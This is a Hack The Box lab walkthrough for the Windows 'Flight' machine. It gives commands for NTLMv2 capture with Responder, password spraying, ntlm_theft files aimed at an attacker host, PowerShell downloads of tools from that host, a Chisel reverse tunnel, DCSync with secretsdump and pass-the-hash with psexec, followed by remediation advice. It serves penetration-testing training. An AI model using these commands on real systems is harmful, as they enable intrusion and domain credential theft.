# Flight — Hack The Box Walkthrough

A walkthrough of the **Flight** machine on Hack The Box, covering Windows domain reconnaissance, subdomain and web-content enumeration, a local file inclusion (LFI) issue, NTLMv2 capture through a remotely included file, password recovery, SMB and Active Directory enumeration, SID brute forcing, password-reuse validation, an NTLM theft workflow, web-share write access, initial command execution through a PHP web shell, Windows service-account impersonation, and privilege escalation through a local service/ token abuse path followed by Kerberos ticket and DCSync-based domain credential extraction.

The initial Nmap scan identifies a Windows Server 2019 host in the `flight.htb` domain. DNS and web enumeration reveal the `school.flight.htb` subdomain and an Aviation School website. The web application appears to allow a remote file to be included. By supplying a file hosted by the assessment machine, the target attempts SMB authentication, allowing Responder to capture an NTLMv2 challenge-response. The recovered credential provides authenticated SMB access and further user enumeration.

SID enumeration identifies domain accounts, and credential validation reveals password reuse. The account `C.Bum` has read/write access to the `Web` share, which contains the website files. Uploading a PHP command-execution web shell to the writable web directory provides an initial shell as `flight\svc_apache`.

The walkthrough then inspects the `development` directory and its ACLs. `C.Bum` has write access and belongs to the `WebDevs` group. The report uses `RunasCs.exe` to execute in the context of `C.Bum`, obtaining a shell as that user and retrieving the user flag.

For the final stage, the report identifies a locally hosted service behind XAMPP and uses Chisel to tunnel to it. The development directory's write permissions allow a second web shell to be placed in the web root and used to run commands. The resulting context is `IIS APPPOOL\\DefaultAppPool`, with the privileges shown in the screenshots. The source notes identify Juicy-PotatoNG as one possible escalation route, then demonstrate a Rubeus/Kerberos ticket workflow and Impacket DCSync to retrieve domain credential material. The recovered Administrator hash is used with pass-the-hash to obtain an elevated shell and retrieve the root flag.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable Hack The Box lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, usernames, passwords, hashes, tickets, and flags are lab-specific. Sensitive values shown in the original screenshots are represented by placeholders in this README.

## Machine Information

| Property | Details |
|---|---|
| Platform | Hack The Box |
| Machine | Flight |
| Difficulty | Medium |
| Operating System | Windows Server 2019 |
| Domain | `flight.htb` |
| Target IP in report | `10.129.228.120` (HTB instance IP; changes per session) |
| Web Subdomain | `school.flight.htb` |
| Web Stack | Apache/PHP and XAMPP components |
| Primary Services | DNS, HTTP, Kerberos, RPC, SMB, LDAP, WinRM |
| Initial Access | LFI-style remote file inclusion leading to NTLMv2 capture |
| Initial Windows Context | `flight\\svc_apache` |
| User Context | `flight\\C.Bum` |
| Privilege Escalation | Web-share write access, service context, Kerberos ticket/DCSync path |
| Tools | Nmap, Gobuster, Responder, Hashcat, SMBMap, Impacket, ntlm_theft, RunasCs, Chisel, Rubeus |
| Final Access | Administrator / elevated domain context |

## Scope

The assessment covers port and service discovery, subdomain enumeration, web directory discovery, LFI validation, outbound SMB authentication capture, NTLMv2 password auditing, SMB share enumeration, SID brute forcing, password-reuse checks, NTLM theft file generation, writable web-share identification, PHP web-shell upload, Windows command execution, user and group enumeration, RunasCs execution, user-flag retrieval, Chisel reverse tunnelling, a second web-shell workflow, Windows privilege enumeration, Kerberos ticket generation, DCSync credential extraction, pass-the-hash authentication, and root-flag retrieval.

## Objectives

- Identify exposed services and the `flight.htb` domain.
- Discover the `school.flight.htb` subdomain.
- Enumerate the web server and identify the file-inclusion weakness.
- Trigger an outbound SMB authentication request and capture the NTLMv2 response.
- Audit the captured response offline.
- Enumerate SMB shares and domain users.
- Identify password reuse and obtain access to the `Web` share.
- Generate and upload NTLM theft files.
- Obtain a shell as `flight\\svc_apache`.
- Inspect development directory permissions and group membership.
- Execute as `C.Bum` and retrieve the user flag.
- Pivot to the local service using Chisel.
- Use the writable development path for further command execution.
- Enumerate token privileges and identify a domain credential-extraction path.
- Obtain Kerberos ticket material and perform DCSync in the lab.
- Authenticate with the recovered Administrator hash and retrieve the root flag.

## Skills & Tools

`Nmap` · `Gobuster` · `Responder` · `Hashcat` · `SMBMap` · `smbclient` · `Impacket lookupsid` · `CrackMapExec / NetExec` · `ntlm_theft.py` · `PHP` · `Apache` · `RunasCs.exe` · `Chisel` · `PowerShell` · `Rubeus` · `Impacket ticketConverter` · `Impacket secretsdump` · `DCSync` · `NTLM` · `Pass-the-Hash`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Subdomain discovery: school.flight.htb
        |
        v
Web directory enumeration
        |
        v
Identify LFI / remote file inclusion behavior
        |
        v
Host a file on the attacker machine
        |
        v
Responder captures NTLMv2 authentication
        |
        v
Offline password audit
        |
        v
Authenticated SMB enumeration
        |
        v
SID brute force and domain user discovery
        |
        v
Password-reuse validation
        |
        v
C.Bum access to writable Web share
        |
        v
NTLM theft file generation and upload
        |
        v
PHP web shell / command execution
        |
        v
Shell as flight\\svc_apache
        |
        v
RunasCs as C.Bum
        |
        v
Retrieve user.txt
        |
        v
Chisel tunnel to local web service
        |
        v
Second web shell through writable development path
        |
        v
Enumerate token privileges
        |
        v
Kerberos ticket workflow with Rubeus
        |
        v
DCSync with Impacket
        |
        v
Administrator NTLM hash
        |
        v
Pass-the-Hash
        |
        v
Retrieve root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a full TCP port scan and service/version detection:

```bash
nmap -p- -T4 -A <TARGET_IP>
```

The scan identifies a Windows Server 2019 host in the `flight.htb` domain. The exposed services include HTTP, SMB, Kerberos, LDAP, RPC and other Windows domain services. The HTTP service is titled **Aviation**, which provides the first lead for web enumeration.

![Flight evidence 01 — Nmap service and version scan](assets/flight-stage-01.png)

### 2. Subdomain Enumeration

Enumerate DNS names and subdomains associated with the target domain. The report identifies the `school.flight.htb` host, which serves the Aviation School website.

Add the discovered names to the local hosts file:

```bash
sudo nano /etc/hosts
```

Example:

```text
<TARGET_IP> flight.htb school.flight.htb
```

Verify resolution:

```bash
getent hosts flight.htb school.flight.htb
```

![Flight evidence 02 — Subdomain enumeration](assets/flight-stage-02.png)

### 3. Web Directory Enumeration

Use Gobuster to enumerate directories and files on the web service:

```bash
gobuster dir \
  -u http://school.flight.htb/ \
  -w <WORDLIST> \
  -x php,html,txt
```

Review the discovered paths and inspect the site manually. The screenshots show the Aviation School landing page and the footer/navigation content.

![Flight evidence 03 — Gobuster results](assets/flight-stage-03.png)

![Flight evidence 04 — Aviation School website](assets/flight-stage-04.png)

![Flight evidence 05 — Website footer and navigation](assets/flight-stage-05.png)

### 4. Identify the File-Inclusion Behavior

The web application appears to accept a file reference that can be used to include content. The report identifies a possible LFI / remote file inclusion path. The important observation is that the application can be induced to access a file path supplied by the requester.

Validate this behavior only against the lab target and use a harmless test file during initial confirmation.

![Flight evidence 06 — Web enumeration and file-inclusion clue](assets/flight-stage-06.png)

![Flight evidence 07 — File-inclusion behavior in the web application](assets/flight-stage-07.png)

### 5. Start Responder

Start Responder on the interface connected to the HTB network:

```bash
sudo responder -I <INTERFACE>
```

Responder listens for name-resolution and authentication events. In the next step, the web application is induced to access a file hosted by the assessment machine, causing the target to attempt SMB authentication.

![Flight evidence 08 — Responder listener](assets/flight-stage-08.png)

### 6. Trigger an Outbound SMB Authentication Attempt

The report supplies a file hosted on the attacker machine to the website's file-inclusion functionality. When the target accesses the remote resource, it attempts SMB authentication to the supplied host. Responder captures the resulting NTLMv2 challenge-response.

Use a controlled file path and the attacker's current VPN interface address. Do not expose the listener outside the authorised lab network.

![Flight evidence 09 — Website request used to trigger outbound authentication](assets/flight-stage-09.png)

![Flight evidence 10 — Captured NTLMv2 response](assets/flight-stage-10.png)

### 7. Audit the Captured NTLMv2 Response

Save the captured challenge-response to a file and perform an offline password audit with Hashcat:

```bash
hashcat -m 5600 <NTLMV2_HASH_FILE> <WORDLIST>
```

The report shows Hashcat processing the captured response and recovering a password. The recovered password is omitted here because it is reusable authentication material.

![Flight evidence 11 — Hashcat audit](assets/flight-stage-11.png)

![Flight evidence 12 — Hashcat result](assets/flight-stage-12.png)

## SMB and Active Directory Enumeration

### 8. Enumerate SMB Shares

Use SMBMap with the recovered service-account credentials:

```bash
smbmap -H <TARGET_IP> \
  -u 'svc_apache' \
  -p '<RECOVERED_PASSWORD>'
```

The report lists the available shares, including `Shared`, `Users` and `Web`. At this stage, the accessible files do not immediately reveal another credential, so continue with domain enumeration.

![Flight evidence 13 — SMBMap share enumeration](assets/flight-stage-13.png)

### 9. Enumerate Domain SIDs and Users

Use Impacket `lookupsid` to enumerate domain SIDs:

```bash
impacket-lookupsid \
  'flight.htb/svc_apache:<PASSWORD>@<TARGET_IP>'
```

The output identifies built-in accounts, domain groups and users such as `S.Moon`, `R.Cold`, `G.Lors`, `L.Kein`, `M.Gold`, `C.Bum`, `W.Walker`, `I.Francis`, `D.Truff`, `V.Stevens`, `svc_apache` and `O.Possum`.

![Flight evidence 14 — SID brute-force enumeration](assets/flight-stage-14.png)

### 10. Extract Usernames from the SID Output

Filter the SID enumeration results to create a username list:

```bash
grep 'SidTypeUser' users-sid.txt \
  | awk -F '\\\\' '{print $2}' \
  > users.txt
```

Review the list before using it in credential-validation checks:

```bash
cat users.txt
```

![Flight evidence 15 — Extracted domain usernames](assets/flight-stage-15.png)

### 11. Check for Password Reuse

The report checks whether the recovered password is reused by other domain users. Perform credential validation only with the small, lab-derived candidate set:

```bash
nxc smb <TARGET_IP> \
  -u users.txt \
  -p '<RECOVERED_PASSWORD>' \
  --continue-on-success
```

The output identifies successful and unsuccessful account matches. Avoid broad spraying or repeated attempts that could lock accounts.

![Flight evidence 16 — SMB password-reuse validation](assets/flight-stage-16.png)

### 12. Identify the C.Bum Account

The password-audit results identify a valid credential associated with `C.Bum`. The report uses this account for further SMB enumeration and finds that it has read/write access to the `Web` share.

Treat the credential as sensitive and do not publish it.

![Flight evidence 17 — Credential-validation result](assets/flight-stage-17.png)

## NTLM Theft and Initial Shell

### 13. Generate NTLM Theft Files

Use `ntlm_theft.py` to generate files that can trigger authentication when opened or previewed by a Windows user:

```bash
python3 ntlm_theft.py \
  -g all \
  -s <ATTACKER_IP> \
  -f flight
```

The generated set includes multiple file formats. The report uses the files that can be placed in a writable SMB location and opened by a user or service.

![Flight evidence 18 — NTLM theft file generation](assets/flight-stage-18.png)

### 14. Start Responder and Upload the Generated Files

Start Responder again:

```bash
sudo responder -I <INTERFACE> -dw
```

Connect to the writable share as `C.Bum`:

```bash
smbclient //<TARGET_IP>/Shared -U 'C.Bum'
```

The original walkthrough shows generated files being uploaded to the share. The upload attempts demonstrate that share permissions differ by file type and directory; only files accepted by the share are transferred.

![Flight evidence 19 — Responder listener for the second capture](assets/flight-stage-19.png)

![Flight evidence 20 — Uploading NTLM theft files to the SMB share](assets/flight-stage-20.png)

### 15. Audit the Captured C.Bum Credential

After the target accesses one of the uploaded files, Responder records another NTLMv2 response. Audit it offline with Hashcat:

```bash
hashcat -m 5600 <NTLMV2_HASH_FILE> <WORDLIST>
```

The report identifies the password associated with `C.Bum`. The password is intentionally redacted.

![Flight evidence 21 — Hashcat recovery for C.Bum](assets/flight-stage-21.png)

### 16. Confirm Web Share Permissions

Use SMBMap to inspect the share permissions for `C.Bum`:

```bash
smbmap -H <TARGET_IP> \
  -u 'C.Bum' \
  -p '<C_BUM_PASSWORD>'
```

The report confirms read/write access to the `Web` share. Enumerate its contents:

```bash
smbclient //<TARGET_IP>/Web -U 'C.Bum'
```

The share contains the website directory, including `school.flight.htb`.

![Flight evidence 22 — Web share read/write permissions](assets/flight-stage-22.png)

### 17. Locate the Website Directory

Within the `Web` share, navigate to the school site directory and inspect its contents:

```text
cd school.flight.htb
ls
```

The listing includes the website files and a `styles` directory. The walkthrough identifies this writable web content as the location for the initial PHP web shell.

![Flight evidence 23 — Website directory listing in the Web share](assets/flight-stage-23.png)

### 18. Prepare the PHP Command-Execution File

The source walkthrough uses a small PHP file that passes a request parameter to the operating-system command interpreter. For a controlled lab, the illustrative structure is:

> The source walkthrough uses a PHP command-execution web shell in this lab stage. For safety, the executable PHP payload is not reproduced here; the following screenshots document the upload location and the resulting command-execution evidence.

This is an intentionally unsafe pattern and must never be deployed on a production website. It is included here only to explain the lab evidence.

![Flight evidence 24 — PHP web-shell source](assets/flight-stage-24.png)

### 19. Upload the Web Shell and Supporting Binary

Upload the PHP file and the required Windows utility to the writable website directory:

```text
put shell.php
put nc64.exe
```

The screenshots show the files appearing in the `styles` directory after upload.

![Flight evidence 25 — Web shell URL and upload location](assets/flight-stage-25.png)

![Flight evidence 26 — Uploaded web shell and utility](assets/flight-stage-26.png)

### 20. Verify Command Execution

Browse to the uploaded PHP file and issue a harmless identity command:

```text
http://school.flight.htb/styles/shell.php?cmd=whoami
```

The response identifies the execution context as `flight\\svc_apache`.

![Flight evidence 27 — Web shell identity check](assets/flight-stage-27.png)

### 21. Obtain a Reverse Shell

Start a listener on the attacking machine:

```bash
nc -lvnp <LISTENER_PORT>
```

Use the web shell to invoke the lab's reverse-shell utility and connect back to the listener. The source screenshots show a successful connection and a Windows command prompt running as `flight\\svc_apache`.

![Flight evidence 28 — Initial reverse shell as svc_apache](assets/flight-stage-28.png)

## User Access as C.Bum

### 22. Enumerate the Development Directory ACL

The initial shell is used to inspect the `development` directory permissions:

```cmd
icacls C:\inetpub\development
```

The output shows that `C.Bum` has write permissions. The report also confirms that `C.Bum` is a member of the `WebDevs` group.

![Flight evidence 29 — Development directory ACL](assets/flight-stage-29.png)

### 23. Enumerate the C.Bum Account

Review the local/domain account details:

```cmd
net user C.Bum
```

The output confirms the `WebDevs` group membership and provides account information relevant to the next step.

![Flight evidence 30 — C.Bum account and group membership](assets/flight-stage-30.png)

### 24. Prepare RunasCs

The walkthrough uses `RunasCs.exe` to launch a process under the `C.Bum` account. The binary is transferred to the target using the existing shell or a temporary HTTP server.

Example download from the target:

```powershell
powershell -c "iwr http://<ATTACKER_IP>/RunasCs.exe -OutFile C:\ProgramData\RunasCs.exe"
```

The screenshots show the tool and supporting binary in `C:\ProgramData`.

![Flight evidence 31 — Downloading RunasCs and supporting utility](assets/flight-stage-31.png)

### 25. Start a Listener and Execute as C.Bum

Start a listener:

```bash
nc -lvnp <LISTENER_PORT>
```

Use RunasCs with the recovered `C.Bum` credentials to start a process that connects back to the listener. The report confirms the resulting shell identity as `flight\\C.Bum`.

![Flight evidence 32 — RunasCs execution and C.Bum reverse shell](assets/flight-stage-32.png)

### 26. Retrieve the User Flag

Navigate to C.Bum's Desktop:

```cmd
cd C:\Users\C.Bum\Desktop
dir
type user.txt
```

The screenshot confirms successful retrieval of `user.txt`. The flag value is omitted from this README.

![Flight evidence 33 — User flag retrieval](assets/flight-stage-33.png)

## Local Service Pivot and Further Enumeration

### 27. Identify the Local Web Service

The host runs XAMPP components, suggesting that additional services may be bound to localhost rather than exposed directly to the network. The report therefore establishes a tunnel to access the local service.

![Flight evidence 34 — Local service and application context](assets/flight-stage-34.png)

### 28. Transfer Chisel to the Target

Download Chisel to the target's `C:\ProgramData` directory:

```powershell
powershell -c "iwr http://<ATTACKER_IP>/chisel.exe -OutFile C:\ProgramData\chisel.exe"
```

Verify that the binary is present:

```cmd
dir C:\ProgramData
```

![Flight evidence 35 — Chisel transfer to the target](assets/flight-stage-35.png)

### 29. Start the Chisel Reverse Tunnel

On the attacking machine, start the Chisel server:

```bash
./chisel server -p 8000 --reverse
```

On the Windows target, connect the client and forward a local service port:

```cmd
chisel.exe client <ATTACKER_IP>:8000 R:8001:127.0.0.1:8000
```

The report confirms that the reverse tunnel is established. The local service can now be reached through the attacker's loopback interface on the forwarded port.

![Flight evidence 36 — Chisel server and client tunnel](assets/flight-stage-36.png)

### 30. Review the Development Directory Write Permission

The report returns to the development directory and confirms that the current `C.Bum` context has write permission. This allows another web-accessible file to be placed in the directory.

![Flight evidence 37 — Flight website and development write-permission context](assets/flight-stage-37.png)

![Flight evidence 38 — Second shell and development directory access](assets/flight-stage-38.png)

### 31. Upload a Second Web Shell

The source walkthrough uploads another web command-execution file into the development directory. The uploaded file is accessed through the local web service exposed by the Chisel tunnel.

![Flight evidence 39 — Second web shell upload](assets/flight-stage-39.png)

### 32. Execute Commands Through the Local Service

Open the forwarded local service in a browser and use the command interface to run basic enumeration commands. The screenshot shows a user listing and confirms that commands execute through the local web application.

![Flight evidence 40 — Local command execution through the tunnel](assets/flight-stage-40.png)

### 33. Obtain the IIS Application Pool Context

The report starts another listener and invokes the reverse-shell utility through the local command interface. The resulting session identifies the process context as `iis apppool\\defaultapppool`.

![Flight evidence 41 — Reverse shell as IIS APPPOOL DefaultAppPool](assets/flight-stage-41.png)

### 34. Enumerate Token Privileges

Run:

```cmd
whoami /priv
```

The output shows the token privileges available to the IIS application-pool context. The screenshot highlights enabled privileges, including `SeChangeNotifyPrivilege`, `SeImpersonatePrivilege` and `SeCreateGlobalPrivilege`. These results guide the subsequent privilege-escalation investigation.

![Flight evidence 42 — IIS application-pool token privileges](assets/flight-stage-42.png)

## Kerberos Ticket and DCSync

### 35. Review the Available Privilege-Escalation Paths

The source notes identify Juicy-PotatoNG as one possible route to a more privileged local context. The demonstrated path instead proceeds with Rubeus to obtain Kerberos ticket material and Impacket to perform DCSync in the lab.

The screenshots show Rubeus being transferred to the target. Treat generated tickets as sensitive authentication material.

![Flight evidence 43 — Rubeus transfer and privilege-escalation preparation](assets/flight-stage-43.png)

### 36. Generate and Save Kerberos Ticket Material

Use the lab's Rubeus workflow to request the relevant Kerberos ticket. The report then saves the ticket output for conversion and use by Impacket.

The exact ticket parameters depend on the account and privileges available in the active lab session. Do not publish the ticket or its encoded contents.

![Flight evidence 44 — Rubeus ticket output](assets/flight-stage-44.png)

### 37. Convert the Ticket for Impacket

The source walkthrough decodes the ticket file and converts the Kerberos ticket into a credential-cache file:

```bash
base64 -d <TICKET_FILE>.b64 > ticket.kirbi
impacket-ticketConverter ticket.kirbi ticket.ccache
```

Set the Kerberos credential cache:

```bash
export KRB5CCNAME=ticket.ccache
```

![Flight evidence 45 — Ticket decoding and conversion](assets/flight-stage-45.png)

### 38. Perform DCSync with Impacket

The report uses Impacket `secretsdump` with the Kerberos ticket to request domain credential material for the Administrator account:

```bash
impacket-secretsdump \
  -k \
  -no-pass \
  -just-dc-user administrator \
  flight.htb/
```

The first attempt reports a Kerberos clock-skew issue. The source then adjusts the target time context and retries. The successful output includes the Administrator NTLM hash and Kerberos key material. These values are intentionally omitted.

![Flight evidence 46 — Initial DCSync attempt and Kerberos error](assets/flight-stage-46.png)

![Flight evidence 47 — Successful DCSync credential extraction](assets/flight-stage-47.png)

## Administrator Access

### 39. Authenticate with Pass-the-Hash

Use the recovered Administrator NTLM hash to authenticate with Impacket's `psexec`:

```bash
impacket-psexec \
  'flight.htb/Administrator@<TARGET_IP>' \
  -hashes ':<ADMINISTRATOR_NTLM_HASH>'
```

The report confirms that the session is running as `NT AUTHORITY\\SYSTEM`, demonstrating elevated access.

![Flight evidence 48 — Administrator pass-the-hash and SYSTEM shell](assets/flight-stage-48.png)

### 40. Retrieve the Root Flag

Navigate to the Administrator Desktop:

```cmd
cd C:\Users\Administrator\Desktop
dir
type root.txt
```

The final screenshot confirms the presence and retrieval of `root.txt`. The flag value is not repeated in this README.

![Flight evidence 49 — Root flag retrieval](assets/flight-stage-49.png)

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Web application accepts attacker-controlled file references | High | Can trigger outbound authentication to an attacker-controlled SMB endpoint |
| NTLMv2 challenge-response exposed to offline password auditing | High | Enables recovery of a reusable account password if weak |
| Password reuse across domain services | High | Allows credentials discovered in one context to unlock other services |
| Writable SMB `Web` share | High | Allows modification of website content |
| PHP command-execution file can be uploaded to web content | Critical | Provides remote command execution as the web-service account |
| `C.Bum` has write access to the development directory | High | Enables modification of files served or used by the application |
| Local service exposed through XAMPP / localhost | Medium | Provides an additional attack surface reachable through tunnelling |
| IIS application-pool token exposes impersonation-related privileges | High | Creates a potential local privilege-escalation path |
| Kerberos ticket material can be used for DCSync | Critical | Enables extraction of domain credential material |
| Administrator NTLM hash recovered | Critical | Enables pass-the-hash authentication |
| SYSTEM-level access obtained | Critical | Demonstrates full host compromise |

## Remediation Recommendations

- Disable or strictly constrain remote file inclusion and local file inclusion functionality.
- Validate file paths against a strict allowlist and prevent user-controlled UNC paths.
- Block outbound SMB from web servers and other application tiers unless explicitly required.
- Restrict NTLM and monitor outbound NTLM authentication attempts.
- Enforce long, unique passwords and prevent password reuse across services.
- Monitor password spraying and configure appropriate lockout and detection controls.
- Restrict SMB share access to the minimum required users and groups.
- Remove write access to production web directories from ordinary domain users.
- Ensure uploaded files cannot execute as server-side code.
- Store application content outside executable web roots where possible.
- Disable PHP command execution functions that are not required by the application.
- Run web services under dedicated least-privileged service identities.
- Review ACLs on `development`, web roots and deployment directories.
- Remove unnecessary `Write`, `Modify`, `WriteOwner` and `WriteDACL` permissions.
- Restrict use of RunasCs and other portable credential-execution tools through application control.
- Avoid exposing administrative or development services on localhost without authentication.
- Monitor and restrict tunnelling tools such as Chisel on production servers.
- Review IIS application-pool identities and remove unnecessary token privileges.
- Apply current Windows security updates and evaluate mitigations for impersonation-based escalation.
- Restrict privileged Kerberos ticket operations and monitor unusual ticket requests.
- Limit DCSync rights to approved domain controllers and tightly controlled identities.
- Monitor replication-rights abuse and unexpected directory replication requests.
- Rotate privileged credentials after any suspected compromise.
- Protect ticket files, NTLM hashes and other credential artifacts as secrets.

## References

- [Hack The Box](https://www.hackthebox.com/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Gobuster](https://github.com/OJ/gobuster)
- [Responder](https://github.com/lgandx/Responder)
- [Hashcat](https://hashcat.net/hashcat/)
- [SMBMap](https://github.com/ShawnDEvans/smbmap)
- [Impacket](https://github.com/fortra/impacket)
- [NetExec](https://github.com/Pennyw0rth/NetExec)
- [ntlm_theft](https://github.com/Greenwolf/ntlm_theft)
- [RunasCs](https://github.com/antonioCoco/RunasCs)
- [Chisel](https://github.com/jpillora/chisel)
- [Rubeus](https://github.com/GhostPack/Rubeus)
- [MITRE ATT&CK — LLMNR/NBT-NS Poisoning and SMB Relay](https://attack.mitre.org/techniques/T1557/001/)
- [MITRE ATT&CK — OS Credential Dumping: DCSync](https://attack.mitre.org/techniques/T1003/006/)
- [MITRE ATT&CK — Pass the Hash](https://attack.mitre.org/techniques/T1550/002/)

---

*All 53 original images are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and retain their original DOCX order. They cover: Nmap output; subdomain and Gobuster enumeration; Aviation School pages; file-inclusion evidence; Responder setup and NTLMv2 capture; Hashcat auditing; SMB share enumeration; SID brute forcing and extracted usernames; password-reuse checks; NTLM theft file generation and SMB upload; recovered C.Bum credential; Web share permissions and directory listing; PHP web-shell source and upload; command execution and svc_apache shell; development ACL and C.Bum group membership; RunasCs transfer and shell; user flag; Chisel transfer and reverse tunnel; local web service; second web shell; command execution; IIS application-pool shell and token privileges; Rubeus ticket workflow; ticket conversion; DCSync attempts and successful credential extraction; pass-the-hash; and root flag. Passwords, NTLM hashes, tickets and flag values are not repeated in this README.*
